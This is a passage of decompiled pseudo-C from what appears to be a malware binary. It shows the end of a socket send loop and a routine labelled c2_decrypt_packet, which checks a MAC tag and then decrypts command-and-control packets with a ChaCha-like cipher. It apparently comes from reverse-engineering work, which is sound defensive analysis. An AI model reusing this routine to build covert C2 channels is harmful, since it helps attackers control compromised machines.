      while (iVar2 = send(param_1,(int)puVar1 + uVar4,uVar9 - uVar4,0x4000), iVar2 < 1) {
        piVar5 = (int *)FUN_00045598();
        if (*piVar5 != 4 && *piVar5 != 0xb) {
          uVar8 = 0xffffffff;
          goto LAB_0001cc24;
        }
        FUN_0004f504(uVar8);
        if (uVar9 <= uVar4) goto LAB_0001cc20;
      }
      uVar4 = uVar4 + iVar2;
    } while (uVar4 < uVar9);
  }
LAB_0001cc20:
  uVar8 = 0;
LAB_0001cc24:
  thunk_FUN_000463a8(puVar1);
  return uVar8;
}

/* ==== c2_decrypt_packet  @0x0001cc54 ==== */
undefined4 c2_decrypt_packet(ushort *param_1,uint param_2,undefined4 param_3,uint *param_4)

{
  uint uVar1;
  undefined4 uVar2;
  ushort *puVar3;
  int iVar4;
  uint uVar5;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 auStack_38 [32];
  
  if (param_2 < 0x1e) {
    return 0xffffffff;
  }
  uVar1 = (uint)(*param_1 >> 8) | (*param_1 & 0xff) << 8;
  if ((uVar1 + 0x1e <= param_2) && (uVar1 <= *param_4)) {
    uVar2 = build_key();
    puVar3 = param_1 + 7;
    mac_tag(uVar2,param_1 + 1,puVar3,uVar1,&local_48);
    iVar4 = uVar1 + 0xe;
    uVar5 = (int)param_1 + iVar4;
    if ((uVar5 & 3) == 0) {
      uVar5 = local_48 ^ *(uint *)((int)param_1 + iVar4) | local_44 ^ *(uint *)(uVar5 + 4) |
              *(uint *)(uVar5 + 8) ^ local_40 | *(uint *)(uVar5 + 0xc) ^ local_3c;
      uVar5 = (uVar5 | uVar5 >> 8 | uVar5 >> 0x10) & 0xff | uVar5 >> 0x18;
    }
    else {
      uVar5 = (uint)(byte)(*(byte *)((int)puVar3 + uVar1 + 1) ^ local_48._1_1_ |
                           (byte)local_48 ^ *(byte *)((int)param_1 + iVar4) |
                           *(byte *)((int)puVar3 + uVar1 + 2) ^ local_48._2_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 3) ^ local_48._3_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 4) ^ (byte)local_44 |
                           *(byte *)((int)puVar3 + uVar1 + 5) ^ local_44._1_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 6) ^ local_44._2_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 7) ^ local_44._3_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 8) ^ (byte)local_40 |
                           *(byte *)((int)puVar3 + uVar1 + 9) ^ local_40._1_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 10) ^ local_40._2_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 0xb) ^ local_40._3_1_ |
                           *(byte *)((int)puVar3 + uVar1 + 0xc) ^ (byte)local_3c |
                           *(byte *)((int)puVar3 + uVar1 + 0xd) ^ local_3c._1_1_ |
                           *(byte *)((int)puVar3 + iVar4) ^ local_3c._2_1_ |
                          local_3c._3_1_ ^ *(byte *)((int)puVar3 + uVar1 + 0xf));
    }
    if (uVar5 == 0) {
      chacha_variant_xor(auStack_38,param_1 + 1,puVar3,param_3,uVar1);
      *param_4 = uVar1;
      return 0;
    }
  }
  return 0xffffffff;
}
